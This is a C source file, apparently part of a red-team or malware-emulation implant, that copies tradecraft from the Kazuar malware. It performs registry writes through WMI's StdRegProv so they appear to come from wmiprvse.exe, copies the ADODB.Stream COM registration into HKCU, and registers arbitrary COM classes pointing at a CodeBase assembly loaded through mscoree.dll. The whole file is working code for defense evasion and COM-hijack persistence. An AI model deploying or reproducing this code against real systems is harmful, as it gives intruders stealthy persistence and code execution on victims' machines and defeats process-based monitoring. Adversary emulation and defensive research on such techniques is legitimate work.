// wmi_registry.c — WMI-based Registry Operations
// Kazuar uses WMI StdRegProv so registry writes appear from wmiprvse.exe
// Technique: IWbemLocator -> ConnectServer -> ExecMethod on StdRegProv
#include "global.h"

#ifdef ENABLE_WMI_REGISTRY

static HRESULT WmiSetStringValue(IWbemServices* pSvc, LONG hDefKey,
    LPCWSTR wszSubKey, LPCWSTR wszValueName, LPCWSTR wszValue)
{
    IWbemClassObject* pClass = NULL;
    IWbemClassObject* pInParamsDefinition = NULL;
    IWbemClassObject* pInParams = NULL;
    IWbemClassObject* pOutParams = NULL;
    HRESULT hr;

    BSTR bstrClass = SysAllocString(L"StdRegProv");
    BSTR bstrMethod = SysAllocString(L"SetStringValue");

    hr = pSvc->lpVtbl->GetObject(pSvc, bstrClass, 0, NULL, &pClass, NULL);
    if (FAILED(hr)) goto cleanup;

    hr = pClass->lpVtbl->GetMethod(pClass, bstrMethod, 0, &pInParamsDefinition, NULL);
    if (FAILED(hr)) goto cleanup;

    hr = pInParamsDefinition->lpVtbl->SpawnInstance(pInParamsDefinition, 0, &pInParams);
    if (FAILED(hr)) goto cleanup;

    VARIANT vDefKey; vDefKey.vt = VT_I4; vDefKey.lVal = hDefKey;
    pInParams->lpVtbl->Put(pInParams, L"hDefKey", 0, &vDefKey, 0);

    VARIANT vSubKey; vSubKey.vt = VT_BSTR; vSubKey.bstrVal = SysAllocString(wszSubKey);
    pInParams->lpVtbl->Put(pInParams, L"sSubKeyName", 0, &vSubKey, 0);

    VARIANT vValName; vValName.vt = VT_BSTR; vValName.bstrVal = SysAllocString(wszValueName);
    pInParams->lpVtbl->Put(pInParams, L"sValueName", 0, &vValName, 0);

    VARIANT vValue; vValue.vt = VT_BSTR; vValue.bstrVal = SysAllocString(wszValue);
    pInParams->lpVtbl->Put(pInParams, L"sValue", 0, &vValue, 0);

    hr = pSvc->lpVtbl->ExecMethod(pSvc, bstrClass, bstrMethod, 0, NULL, pInParams, &pOutParams, NULL);

cleanup:
    SysFreeString(vValue.bstrVal);
    SysFreeString(vValName.bstrVal);
    SysFreeString(vSubKey.bstrVal);
    SysFreeString(bstrMethod);
    SysFreeString(bstrClass);
    if (pOutParams) pOutParams->lpVtbl->Release(pOutParams);
    if (pInParams) pInParams->lpVtbl->Release(pInParams);
    if (pInParamsDefinition) pInParamsDefinition->lpVtbl->Release(pInParamsDefinition);
    if (pClass) pClass->lpVtbl->Release(pClass);
    return hr;
}

static HRESULT WmiCreateKey(IWbemServices* pSvc, LONG hDefKey, LPCWSTR wszSubKey)
{
    IWbemClassObject* pClass = NULL;
    IWbemClassObject* pInParamsDefinition = NULL;
    IWbemClassObject* pInParams = NULL;
    IWbemClassObject* pOutParams = NULL;
    HRESULT hr;

    BSTR bstrClass = SysAllocString(L"StdRegProv");
    BSTR bstrMethod = SysAllocString(L"CreateKey");

    hr = pSvc->lpVtbl->GetObject(pSvc, bstrClass, 0, NULL, &pClass, NULL);
    if (FAILED(hr)) goto cleanup;

    hr = pClass->lpVtbl->GetMethod(pClass, bstrMethod, 0, &pInParamsDefinition, NULL);
    if (FAILED(hr)) goto cleanup;

    hr = pInParamsDefinition->lpVtbl->SpawnInstance(pInParamsDefinition, 0, &pInParams);
    if (FAILED(hr)) goto cleanup;

    VARIANT vDefKey; vDefKey.vt = VT_I4; vDefKey.lVal = hDefKey;
    pInParams->lpVtbl->Put(pInParams, L"hDefKey", 0, &vDefKey, 0);

    VARIANT vSubKey; vSubKey.vt = VT_BSTR; vSubKey.bstrVal = SysAllocString(wszSubKey);
    pInParams->lpVtbl->Put(pInParams, L"sSubKeyName", 0, &vSubKey, 0);

    hr = pSvc->lpVtbl->ExecMethod(pSvc, bstrClass, bstrMethod, 0, NULL, pInParams, &pOutParams, NULL);

cleanup:
    SysFreeString(vSubKey.bstrVal);
    SysFreeString(bstrMethod);
    SysFreeString(bstrClass);
    if (pOutParams) pOutParams->lpVtbl->Release(pOutParams);
    if (pInParams) pInParams->lpVtbl->Release(pInParams);
    if (pInParamsDefinition) pInParamsDefinition->lpVtbl->Release(pInParamsDefinition);
    if (pClass) pClass->lpVtbl->Release(pClass);
    return hr;
}

static IWbemServices* ConnectWmi64(void) {
    IWbemLocator* pLoc = NULL;
    IWbemServices* pSvc = NULL;
    IWbemContext* pCtx = NULL;
    HRESULT hr;

    hr = CoCreateInstance(&CLSID_WbemLocator, NULL, CLSCTX_INPROC_SERVER,
                          &IID_IWbemLocator, (LPVOID*)&pLoc);
    if (FAILED(hr)) return NULL;

    // Force 64-bit registry view (like Kazuar)
    hr = CoCreateInstance(&CLSID_WbemContext, NULL, CLSCTX_INPROC_SERVER,
                          &IID_IWbemContext, (LPVOID*)&pCtx);
    if (SUCCEEDED(hr)) {
        VARIANT vArch; vArch.vt = VT_I4; vArch.lVal = 64;
        pCtx->lpVtbl->SetValue(pCtx, L"__ProviderArchitecture", 0, &vArch);
        pCtx->lpVtbl->SetValue(pCtx, L"__RequiredArchitecture", 0, &vArch);
    }

    BSTR bstrNamespace = SysAllocString(L"ROOT\\DEFAULT");
    hr = pLoc->lpVtbl->ConnectServer(pLoc, bstrNamespace, NULL, NULL, NULL, 0, NULL, pCtx, &pSvc);
    SysFreeString(bstrNamespace);

    if (pCtx) pCtx->lpVtbl->Release(pCtx);
    pLoc->lpVtbl->Release(pLoc);

    if (FAILED(hr)) return NULL;

    hr = CoSetProxyBlanket((IUnknown*)pSvc, RPC_C_AUTHN_WINNT, RPC_C_AUTHZ_NONE, NULL,
                           RPC_C_AUTHN_LEVEL_CALL, RPC_C_IMP_LEVEL_IMPERSONATE, NULL, EOAC_NONE);
    if (FAILED(hr)) { pSvc->lpVtbl->Release(pSvc); return NULL; }

    return pSvc;
}

#define HKCU 0x80000001

BOOL CopyADODBStreamRegistration(void) {
    DebugLog("[WMI] Copying ADODB.Stream registration HKCR -> HKCU");
    IWbemServices* pSvc = ConnectWmi64();
    if (!pSvc) { DebugLog("[-] WMI connect failed"); return FALSE; }

    LPCWSTR wszClsidKey = L"Software\\Classes\\CLSID\\{00000566-0000-0010-8000-00AA006D2EA4}";
    LPCWSTR wszInproc = L"Software\\Classes\\CLSID\\{00000566-0000-0010-8000-00AA006D2EA4}\\InprocServer32";

    WmiCreateKey(pSvc, HKCU, wszClsidKey);
    WmiCreateKey(pSvc, HKCU, wszInproc);
    WmiSetStringValue(pSvc, HKCU, wszClsidKey, L"", L"ADODB.Stream");
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"msado15.dll");
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");

    pSvc->lpVtbl->Release(pSvc);
    DebugLog("[WMI] ADODB.Stream registration copied to HKCU");
    return TRUE;
}

BOOL RegisterCOMClass(LPCWSTR wszClsid, LPCWSTR wszAssemblyPath) {
    IWbemServices* pSvc = ConnectWmi64();
    if (!pSvc) return FALSE;

    WCHAR wszKey[256], wszInproc[280];
    _snwprintf_s(wszKey, 256, _TRUNCATE,
        L"Software\\Classes\\CLSID\\%s", wszClsid);
    _snwprintf_s(wszInproc, 280, _TRUNCATE,
        L"Software\\Classes\\CLSID\\%s\\InprocServer32", wszClsid);

    WmiCreateKey(pSvc, HKCU, wszKey);
    WmiCreateKey(pSvc, HKCU, wszInproc);
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"", L"mscoree.dll");
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"ThreadingModel", L"Both");
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"CodeBase", wszAssemblyPath);
    WmiSetStringValue(pSvc, HKCU, wszInproc, L"RuntimeVersion", L"v4.0.30319");

    CHAR msg[512];
    _snprintf_s(msg, sizeof(msg), _TRUNCATE, "[WMI] Registered COM class %ls", wszClsid);
    DebugLog(msg);

    pSvc->lpVtbl->Release(pSvc);
    return TRUE;
}

#endif // ENABLE_WMI_REGISTRY
